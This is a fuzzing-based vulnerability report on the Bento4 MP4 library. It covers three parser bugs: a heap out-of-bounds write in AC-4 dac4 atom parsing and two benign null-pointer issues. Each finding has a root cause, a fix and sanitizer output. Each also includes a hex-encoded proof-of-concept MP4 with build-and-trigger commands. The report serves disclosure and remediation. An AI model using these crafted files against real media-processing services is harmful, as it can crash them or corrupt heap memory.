# Bento4

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-787
**Upstream report**: [#1091](https://github.com/axiomatic-systems/Bento4/issues/1091), [#1092](https://github.com/axiomatic-systems/Bento4/issues/1092), [#1093](https://github.com/axiomatic-systems/Bento4/issues/1093)
**Evidence type**: UBSAN, ASAN

---


## Finding 1: Heap buffer overflow write in AC-4 dac4 atom parsing (presentation_name[256] OOB)

- **Severity**: high
- **CWE**: CWE-122
- **Sanitizer**: UndefinedBehaviorSanitizer (bounds) + AddressSanitizer-compatible
- **Location**: `Source/C++/Core/Ap4Dac4Atom.cpp:367`

**Root cause.** During AC-4 (dac4) audio sample-entry DSI parsing, presentation.d.v1.alternative_info.name_len is an attacker-controlled 16-bit unsigned field (max 0xFFFF). The following for loop writes name_len bytes one-by-one into the fixed-size unsigned char presentation_name[256] array (defined at Ap4Dac4Atom.h:59). When name_len>256 an out-of-bounds write occurs. The presentations array is heap-allocated with new[] at Ap4Dac4Atom.cpp:196 (n_presentations PresentationV1 objects), so the OOB write lands on the heap (following fields of the same struct, adjacent presentations elements, or heap metadata); with name_len=0xFFFF up to ~65KB can be written past the buffer.

**Impact.** Any Bento4 application that parses untrusted MP4/ISOBMFF files (mp4dump, mp4info, mp4enc, HLS packagers, server-side transcoding/validation) can be made to perform a heap OOB write with a single malicious dac4 atom: on ASan/UBSan builds the process aborts immediately (DoS); on plain production builds the OOB write corrupts the heap, typically causing a crash (segfault) or silent memory corruption, and combined with heap-layout control there is a potential for code execution.

**Remediation.** Validate name_len before writing into presentation_name: reject or clamp if name_len > 256 (or bound it by the remaining available DSI bits); also add bounds checks to every input-controlled-length loop in alternative_info (n_targets/target_md_compat/target_device_category) and the substream/emdf loops. A more robust fix is to allocate dynamically based on name_len and check remaining bits before each write.

**Reproduction.**

- PoC file: `poc_dac4.mp4 (= p0.mp4, md5 203b83baf7be37c6dca646787a3e027b)`
- Exit code: `132`

```
--- this task fatal build (build/out/bento4_ap4_file_fuzzer, -fno-sanitize-recover=all) ---
$ ASAN_OPTIONS=detect_leaks=0:abort_on_error=1 ./build/out/bento4_ap4_file_fuzzer poc_dac4.mp4
Running LLVMFuzzerInitialize ...
continue...
Illegal instruction
$ echo $?
132

--- same source recover mode (ap4_fuzzer / mp4dump) full UBSan report ---
$ ./ap4_fuzzer poc_dac4.mp4
/work++/Core/Ap4Dac4Atom.cpp:367:79: runtime error: index 256 out of bounds for type 'unsigned char [256]'
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior /work++/Core/Ap4Dac4Atom.cpp:367:79 in 
$ echo $?
1
```

**Reproducer command.**

```bash
set -euxo pipefail
# ---- Bento4 dac4 heap out-of-bounds write - standalone reproduction (any machine) ----
# 1) rebuild the POC from this report poc_hex
python3 -c "import binascii; open('poc_dac4.mp4','wb').write(binascii.unhexlify('0000001c667479706d70343169736f6d0000000069736f6d69736f320000012c6d6f6f760000006c6d766864000000000000000000000000000003e8000000000001000001000000000000000000000000010000000000000000000000000000000100000000000000000000000000000000000000000000000000000000000000000000000000000000000000000002000000b87472616b000000b06d646961000000206d646864000000000000000000000000000003e800000000000000000000002668646c7200000000000000007669646500000000000000000000000042656e746f34000000626d696e660000005a7374626c000000527374736400000000000000010000004261632d34000000000000000100000000000000000002001000000000000100000000001e646163342000010000000000000000000100380000000020ffff'))"
# 2) get the Bento4 source with dac4 parsing (the 1.6.0.0 baseline contains the vulnerability; newer commits may already be fixed)
git clone https://github.com/axiomatic-systems/Bento4.git
cd Bento4 && git checkout v1.6.0-639
# 3) build mp4dump with ASan+UBSan (recover mode)
cmake -DCMAKE_C_COMPILER=clang -DCMAKE_CXX_COMPILER=clang++ \
      -DCMAKE_C_FLAGS='-fsanitize=address,undefined' \
      -DCMAKE_CXX_FLAGS='-fsanitize=address,undefined' \
      -DCMAKE_EXE_LINKER_FLAGS='-fsanitize=address,undefined' .
make mp4dump
# 4) trigger the out-of-bounds write (recover mode prints the report, exit 1; with -fno-sanitize-recover=all it becomes SIGILL exit 132)
./mp4dump ../poc_dac4.mp4
# expected output: Ap4Dac4Atom.cpp:367:79: runtime error: index 256 out of bounds for type 'unsigned char [256]'
```

---

## Finding 2: avcC config-atom parse triggers NULL pointer in AP4_DataBuffer copy ctor (UBSan nonnull, benign UB)

- **Severity**: low
- **CWE**: CWE-476
- **Sanitizer**: UndefinedBehaviorSanitizer (nonnull-attribute)
- **Location**: `Source/C++/Core/Ap4DataBuffer.cpp:83`

**Root cause.** avcC/hvcC config-atom parsing (Ap4AvccAtom.cpp:166) executes m_SequenceParameters.Append(AP4_DataBuffer()) for each SPS/PPS, invoking the AP4_DataBuffer copy constructor (Ap4DataBuffer.cpp:83): AP4_CopyMemory(m_Buffer, other.m_Buffer, m_BufferSize). When the copied AP4_DataBuffer() is default-constructed (m_Buffer=NULL, m_DataSize=0), other.m_Buffer is NULL with length 0, violating the nonnull attribute of AP4_CopyMemory/memcpy. Because size==0, memcpy performs no actual memory access, so there is no memory corruption — a benign library-inherent UB.

**Impact.** On builds with UBSan and -fno-sanitize-recover=all, an MP4 containing an avcC/hvcC atom terminates the process with SIGILL (availability impact / local DoS); production builds without sanitizers are unaffected at runtime and there is no memory corruption.

**Remediation.** In the AP4_DataBuffer copy constructor, SetData and AppendData, skip the AP4_CopyMemory call when data==NULL or size==0 (consistent with the existing guard already present in AppendData at line 185).

**Reproduction.**

- PoC file: `poc_avcc.mp4 (= p2.mp4, md5 a91120cbeafa61bf1fbc4849d0cc06fe)`
- Exit code: `132`

```
--- this task fatal build (build/out/bento4_ap4_file_fuzzer) ---
$ ASAN_OPTIONS=detect_leaks=0:abort_on_error=1 ./build/out/bento4_ap4_file_fuzzer poc_avcc.mp4
Running LLVMFuzzerInitialize ...
continue...
Illegal instruction
$ echo $?
132

--- same source recover mode (ap4_fuzzer) full UBSan report ---
$ ./ap4_fuzzer poc_avcc.mp4
/work++/Core/Ap4DataBuffer.cpp:83:5: runtime error: null pointer passed as argument 2, which is declared to never be null
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior /work++/Core/Ap4DataBuffer.cpp:83:5 in 
$ echo $?
1
```

**Reproducer command.**

```bash
set -euxo pipefail
# ---- Bento4 avcC NULL pointer (UBSan nonnull) - standalone reproduction ----
python3 -c "import binascii; open('poc_avcc.mp4','wb').write(binascii.unhexlify('0000001c667479706d70343169736f6d0000000069736f6d69736f320000015a6d6f6f760000006c6d766864000000000000000000000000000003e8000000000001000001000000000000000000000000010000000000000000000000000000000100000000000000000000000000000000000000000000000000000000000000000000000000000000000000000002000000e67472616b000000de6d646961000000206d646864000000000000000000000000000003e800000000000000000000002668646c7200000000000000007669646500000000000000000000000042656e746f34000000906d696e66000000887374626c000000807374736400000000000000000000000000000000000000000000000000520000000000010000007061766331000000000000000100000000000000000000000000000000014000f000480000004800000000000000010042656e746f3443616d0000000000000000000000000000000000000000000000000018ffff00000018617663430164001effe100046740001e01000168'))"
git clone https://github.com/axiomatic-systems/Bento4.git
cd Bento4 && git checkout v1.6.0-639
cmake -DCMAKE_C_COMPILER=clang -DCMAKE_CXX_COMPILER=clang++ \
      -DCMAKE_C_FLAGS='-fsanitize=address,undefined' \
      -DCMAKE_CXX_FLAGS='-fsanitize=address,undefined' \
      -DCMAKE_EXE_LINKER_FLAGS='-fsanitize=address,undefined' .
make mp4dump
./mp4dump ../poc_avcc.mp4
# expected output: Ap4DataBuffer.cpp:83:5: runtime error: null pointer passed as argument 2, which is declared to never be null
```

---

## Finding 3: ohdr atom parse triggers NULL destination in AP4_DataBuffer::SetData (UBSan nonnull, benign UB)

- **Severity**: low
- **CWE**: CWE-476
- **Sanitizer**: UndefinedBehaviorSanitizer (nonnull-attribute)
- **Location**: `Source/C++/Core/Ap4DataBuffer.cpp:175`

**Root cause.** ohdr (OMA DRM) atom parsing (Ap4OhdrAtom.cpp:119) reads a 16-bit textual_headers_length and then calls m_TextualHeaders.SetData((AP4_Byte*)buffer, textual_headers_length). When textual_headers_length==0 (as in the POC), m_TextualHeaders never had its internal buffer allocated (m_Buffer==NULL), and SetData runs AP4_CopyMemory(m_Buffer=NULL, data, 0) at Ap4DataBuffer.cpp:175, violating the nonnull attribute of argument 1 (dst). With size==0 no memory is accessed, so there is no actual memory corruption — a benign library-inherent UB.

**Impact.** On builds with UBSan and -fno-sanitize-recover=all, an ohdr atom with a zero-length textual headers section terminates the process with SIGILL (availability impact / local DoS); production builds without sanitizers are unaffected at runtime and there is no memory corruption.

**Remediation.** In AP4_DataBuffer::SetData (and copy ctor/AppendData), skip AP4_CopyMemory when size==0 or data==NULL; or in ohdr parsing, do not call SetData when textual_headers_length==0.

**Reproduction.**

- PoC file: `poc_ohdr.mp4 (= p1.mp4, md5 539bb83e935c7b2e87845062bae8b588)`
- Exit code: `132`

```
--- this task fatal build (build/out/bento4_ap4_file_fuzzer) ---
$ ASAN_OPTIONS=detect_leaks=0:abort_on_error=1 ./build/out/bento4_ap4_file_fuzzer poc_ohdr.mp4
Running LLVMFuzzerInitialize ...
continue...
Illegal instruction
$ echo $?
132

--- same source recover mode (ap4_fuzzer) full UBSan report ---
$ ./ap4_fuzzer poc_ohdr.mp4
/work++/Core/Ap4DataBuffer.cpp:175:5: runtime error: null pointer passed as argument 1, which is declared to never be null
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior /work++/Core/Ap4DataBuffer.cpp:175:5 in 
$ echo $?
1
```

**Reproducer command.**

```bash
set -euxo pipefail
# ---- Bento4 ohdr NULL pointer (UBSan nonnull) - standalone reproduction ----
python3 -c "import binascii; open('poc_ohdr.mp4','wb').write(binascii.unhexlify('0000001c6674797069736f6d0000000069736f6d69736f326d7034310000012e6f686472000000706d766864000000000000000000000000000003e8000003e8000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000b67472616b0000005c746b6864000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000526d646961000000206d6468640000000000000000000000000000000000000000000000000000002a68646c7200000000000000000000000000000000000000000000000000000000000000000000'))"
git clone https://github.com/axiomatic-systems/Bento4.git
cd Bento4 && git checkout v1.6.0-639
cmake -DCMAKE_C_COMPILER=clang -DCMAKE_CXX_COMPILER=clang++ \
      -DCMAKE_C_FLAGS='-fsanitize=address,undefined' \
      -DCMAKE_CXX_FLAGS='-fsanitize=address,undefined' \
      -DCMAKE_EXE_LINKER_FLAGS='-fsanitize=address,undefined' .
make mp4dump
./mp4dump ../poc_ohdr.mp4
# expected output: Ap4DataBuffer.cpp:175:5: runtime error: null pointer passed as argument 1, which is declared to never be null
```

---
